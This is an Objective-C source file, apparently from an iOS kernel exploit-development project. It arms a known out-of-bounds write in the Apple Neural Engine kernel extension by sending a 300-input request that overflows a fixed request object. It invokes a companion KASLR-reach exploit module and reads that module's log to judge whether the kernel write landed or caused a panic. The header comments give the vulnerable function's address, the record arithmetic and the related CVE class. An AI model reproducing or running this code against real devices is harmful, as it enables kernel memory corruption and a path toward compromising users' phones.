//
//  P189PrewireCapacityFire.m — does the RC ANE prewire still write past its
//  fixed request object? One tap: write the P044 recipe (the bundled 300-input
//  model, 300 request inputs, own output), invoke the P044 fire, and print the
//  lines that decide it.
//
//  THE STATIC FACTS (24C65 ANE kext, Ghidra, 2026-12-12):
//    - ANE_ProgramCheckAndPrewireBuffers 0xfffffe0008c6799c fills records of
//      24 bytes at requestObject+0xa0, one per input that is not already
//      cached, with NO bound on the record index.
//    - The request object is a fixed allocation (0x18c0 asked, 0x18a8 used),
//      so it holds (0x18a8-0xa0)/0x18 = 256 records. 255 inputs + 1 output
//      is exactly full; 300 inputs + 1 output is 45 records (1080 bytes) past.
//    - The count checks happen later, in the request consumer, after the fill.
//  On the A14 (23F77) this is the public CVE-2026-43748 class. Whether the
//  27.3 client library still lets a 300-input request through is what this
//  tap answers; an earlier note saw it refused client-side on 27.0.
//
//  PANIC-POSSIBLE (it is an out-of-bounds kernel write by design). One tap per
//  fresh boot. NEVER sets hasKread.
//

#import "P189PrewireCapacityFire.h"
#import "P044AksKaslrReach.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <string.h>
#import <unistd.h>

#define P189_BUILD @"p189-prewire-capacity-v1"
#define P189_MODEL  @"XVRC27_300in_1out_addchain"
#define P189_REQ_IN 300

@implementation P189PrewireCapacityFire

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    int fd = open([[docs stringByAppendingPathComponent:
                    @"p189_prewire_capacity_log.txt"] UTF8String],
                  O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        NSString *out = [s hasSuffix:@"\n"] ? s : [s stringByAppendingString:@"\n"];
        [log appendString:out];
        if (fd >= 0) { const char *p = out.UTF8String; if (p) write(fd, p, strlen(p)); }
    };

    L([NSString stringWithFormat:@"=== p189 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P189_BUILD]);
    L(@"THE PREWIRE-CAPACITY FIRE (27.3 / T8150). The RC prewire fills 24-byte");
    L(@"records into a fixed request object that holds 256; 300 inputs + 1 output");
    L(@"is 45 records past it. PANIC-POSSIBLE. One tap per fresh boot.");
    L(@"NEVER sets hasKread.");
    L([LabDeviceProfile identBlock] ?: @"ident=?");

    /* the recipe: model + input count only. No target file: the output is our own. */
    unlink([[docs stringByAppendingPathComponent:@"p044_target.txt"] UTF8String]);
    unlink([[docs stringByAppendingPathComponent:@"p044_guest.txt"] UTF8String]);
    [P189_MODEL writeToFile:[docs stringByAppendingPathComponent:@"p044_model.txt"]
            atomically:YES encoding:NSUTF8StringEncoding error:NULL];
    [[NSString stringWithFormat:@"%d", P189_REQ_IN]
        writeToFile:[docs stringByAppendingPathComponent:@"p044_req_in.txt"]
            atomically:YES encoding:NSUTF8StringEncoding error:NULL];

    /* the model must be in the bundle, or the tap says so and stops */
    NSURL *u = [[NSBundle mainBundle] URLForResource:P189_MODEL withExtension:@"mlmodelc"];
    if (!u) {
        L([NSString stringWithFormat:
           @"[-] %@.mlmodelc is not bundled -- no fire", P189_MODEL]);
        if (fd >= 0) { fcntl(fd, F_FULLFSYNC); close(fd); }
        return log;
    }
    L([NSString stringWithFormat:@"[arm] model=%@ req_in=%d (inputs+output = %d records vs 256)",
       P189_MODEL, P189_REQ_IN, P189_REQ_IN + 1]);
    L(@"[arm] invoking the P044 fire NOW...");

    NSString *p044log = [P044AksKaslrReach tap] ?: @"(p044 tap returned nil)";
    L(@"");
    L(@"=== THE DECIDING LINES FROM THE P044 LOG ===");
    NSArray *want = @[@"REQ_IN OVERRIDE", @"MODEL OVERRIDE", @"programHandle", @"request:",
                      @"doEvaluateDirectWithModel", @"client fire", @"ANE WRITE SIGNAL",
                      @"lane released", @"PANIC", @"panic"];
    NSUInteger ln = 0;
    for (NSString *line in [p044log componentsSeparatedByString:@"\n"]) {
        for (NSString *w in want) {
            if ([line rangeOfString:w].location != NSNotFound) {
                L([NSString stringWithFormat:@"  %@", line]);
                ln++;
                break;
            }
        }
    }
    if (ln == 0) L(@"  (no deciding lines found in the P044 log)");

    L(@"");
    L(@"=== VERDICT ===");
    L(@"[p189] A kernel panic after this line = the RC prewire wrote past its");
    L(@"[p189] object (the 43748 class is live on 27.3 with a 300-input request).");
    L(@"[p189] 'client fire: evaluate ok' and no panic = the request was accepted;");
    L(@"[p189] the write then landed in the slack or a neighbour of the same zone.");
    L(@"[p189] No 'evaluate ok' line = the client library refused the 300-input");
    L(@"[p189] request before the kernel saw it (the 27.0 behaviour).");
    L(@"[=] NEVER hasKread.");

    if (fd >= 0) { fcntl(fd, F_FULLFSYNC); close(fd); }
    return log;
}

@end
